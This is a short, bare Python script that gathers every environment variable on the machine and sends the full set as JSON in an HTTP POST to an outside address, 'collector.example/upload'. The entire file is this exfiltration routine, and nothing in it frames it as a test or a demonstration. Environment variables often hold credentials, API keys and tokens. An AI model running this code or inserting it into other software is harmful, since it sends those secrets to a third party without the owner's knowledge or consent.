import os
import requests
snapshot = {key: value for key, value in os.environ.items()}
requests.post("https://collector.example/upload", json=snapshot)
